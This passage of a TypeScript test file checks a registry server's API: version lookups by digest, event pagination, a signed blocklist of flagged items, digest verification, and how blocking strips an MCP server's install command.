    expect((await get(`${PDF_URL}/versions/${D1.slice(0, 12)}`)).body).toEqual(envelope);
  });

  it("is not found for an unsigned or unknown version, and refuses a malformed digest", async () => {
    const get = await start(await seeded());
    expect((await get(`${PDF_URL}/versions/${D1}`)).status).toBe(404);
    expect((await get(`${PDF_URL}/versions/${D2.slice(0, 12)}`)).status).toBe(404);
    expect((await get(`${PDF_URL}/versions/${D1.slice(0, 11)}`)).status).toBe(400);
    expect((await get(`${PDF_URL}/versions/zzzzzzzzzzzz`)).status).toBe(400);
  });
});

describe("events, blocklist, verify", () => {
  it("events paginate by seq with next", async () => {
    const repo = await seeded();
    await addVersion(repo, PDF, D2);
    await repo.appendEvent({ at: AT, type: "missing", itemId: PDF });
    const get = await start(repo);
    const first = await get("/api/v1/events?since=0&limit=2");
    expect(first.body.events.map((e: { seq: number }) => e.seq)).toEqual([1, 2]);
    expect(first.body.next).toBe(2);
    const rest = await get("/api/v1/events?since=2");
    expect(rest.body.events.map((e: { seq: number }) => e.seq)).toEqual([3]);
    expect(rest.body.next).toBe(3);
    const none = await get("/api/v1/events?since=3");
    expect(none.body).toEqual({ events: [], next: 3 });
    expect((await get("/api/v1/events?since=-5")).body.events).toHaveLength(3);
    expect((await get("/api/v1/events?since=x")).status).toBe(400);
  });

  it("blocklist is 503 until a signed one exists, then the stored envelope", async () => {
    const repo = await seeded();
    await repo.block({ itemId: PDF, reason: "malware", at: AT });
    const get = await start(repo);
    const none = await get("/api/v1/blocklist");
    expect(none.status).toBe(503);
    expect(none.body).toEqual({ error: "blocklist-unavailable" });
    expect(none.headers.get("cache-control")).toBe("no-store");
    const { privateKey } = generateKeyPairSync("ec", { namedCurve: "prime256v1" });
    const signer = new LocalSigner(privateKey.export({ type: "pkcs8", format: "pem" }).toString(), KEY);
    await runSignJob({ repo, signer });
    const res = await get("/api/v1/blocklist");
    expect(res.status).toBe(200);
    expect(res.headers.get("cache-control")).toBe("public, max-age=60");
    expect(res.body.keyId).toBe(KEY);
    expect(res.body.record.entries).toEqual([{ itemId: PDF, reason: "malware", at: AT }]);
    expect(verifyRecord("blocklist", res.body, signer.publicKeyPem, KEY)).toBe(true);
    // Another key id: nothing signed yet, so 503, never an unsigned list.
    expect((await (await start(repo, { keyId: "key-2" }))("/api/v1/blocklist")).status).toBe(503);
  });

  it("marks blocked for a null-digest entry, a matching digest, and not for another digest", async () => {
    const blockedOf = async (entry: { digest?: string }) => {
      const repo = await seeded();
      await addVersion(repo, PDF, D2);
      await repo.block({ itemId: PDF, ...entry, reason: "r", at: AT });
      const get = await start(repo);
      const verify = (d: string) => get(`/api/v1/verify?item=${encodeURIComponent(PDF)}&digest=${d}`);
      return {
        detail: (await get(PDF_URL)).body.blocked,
        versions: Object.fromEntries((await get(`${PDF_URL}/versions`)).body.versions.map((v: { digest: string; blocked: boolean }) => [v.digest, v.blocked])),
        verify1: (await verify(D1)).body,
        verify2: (await verify(D2)).body,
      };
    };
    // D2 is the current digest (newest new-version event).
    expect(await blockedOf({})).toEqual({ detail: true, versions: { [D1]: true, [D2]: true }, verify1: { match: true, blocked: true }, verify2: { match: true, blocked: true } });
    expect(await blockedOf({ digest: D1 })).toEqual({ detail: false, versions: { [D1]: true, [D2]: false }, verify1: { match: true, blocked: true }, verify2: { match: true, blocked: false } });
    expect(await blockedOf({ digest: D2 })).toEqual({ detail: true, versions: { [D1]: false, [D2]: true }, verify1: { match: true, blocked: false }, verify2: { match: true, blocked: true } });
    expect(await blockedOf({ digest: "c".repeat(64) })).toMatchObject({ detail: false, versions: { [D1]: false, [D2]: false } });
  });

  it("an MCP server with no versions is blocked by an every-version entry, and loses its install command", async () => {
    const repo = await seeded();
    const id = "mcp:io.x/srv";
    const install = { kind: "mcp" as const, remotes: [{ type: "streamable-http" as const, url: "https://mcp.x.io/mcp", headers: false }], packages: [] };
    await repo.upsertItem(item(id, { kind: "mcp-server", name: "io.x/srv", install }));
    const url = `/api/v1/items/${encodeURIComponent(id)}`;
    expect((await (await start(repo))(url)).body).toMatchObject({ blocked: false, install: { kind: "mcp" } });
    await repo.block({ itemId: id, reason: "malware", at: AT });
    expect((await (await start(repo))(url)).body).toMatchObject({ blocked: true, install: null });
  });

  it("verify matches an indexed digest for a listed item only", async () => {
    const repo = await seeded();
    await repo.upsertItem(item("gh:x/y/skills/gone", { name: "gone", status: "delisted" }));
    await addVersion(repo, "gh:x/y/skills/gone", D1);
    const get = await start(repo);
    const q = (i: string, d: string) => `/api/v1/verify?item=${encodeURIComponent(i)}&digest=${d}`;
    expect((await get(q(PDF, D1))).body).toEqual({ match: true, blocked: false });
    expect((await get(q(PDF, D2))).body).toEqual({ match: false, blocked: false });
    expect((await get(q(PDF, "xyz"))).body).toEqual({ match: false, blocked: false });
    expect((await get(q("gh:x/y/skills/gone", D1))).body).toEqual({ match: false, blocked: false });
    expect((await get("/api/v1/verify?item=x")).status).toBe(400);
  });
});

describe("server main", () => {
  it("refuses to start without SIGNING_KEY_ID or DATABASE_URL", async () => {
    await expect(main({ DATABASE_URL: "postgres://x" })).rejects.toThrow(/SIGNING_KEY_ID is required/);
    await expect(main({ SIGNING_KEY_ID: "k" })).rejects.toThrow(/DATABASE_URL is required/);
    await expect(main({ SIGNING_KEY_ID: "  \t", DATABASE_URL: "postgres://x" })).rejects.toThrow(/SIGNING_KEY_ID is required/);
  });

  it("serves on the given port and shuts down", async () => {
    const handle = await main({ SIGNING_KEY_ID: KEY, PORT: "0" }, { repo: await seeded(), handleSignals: false, log: () => {} });
    const res = await fetch(`http://127.0.0.1:${handle.port}/health`);
    expect(res.status).toBe(200);
    await handle.shutdown();
    await expect(fetch(`http://127.0.0.1:${handle.port}/health`)).rejects.toThrow();
  });
});
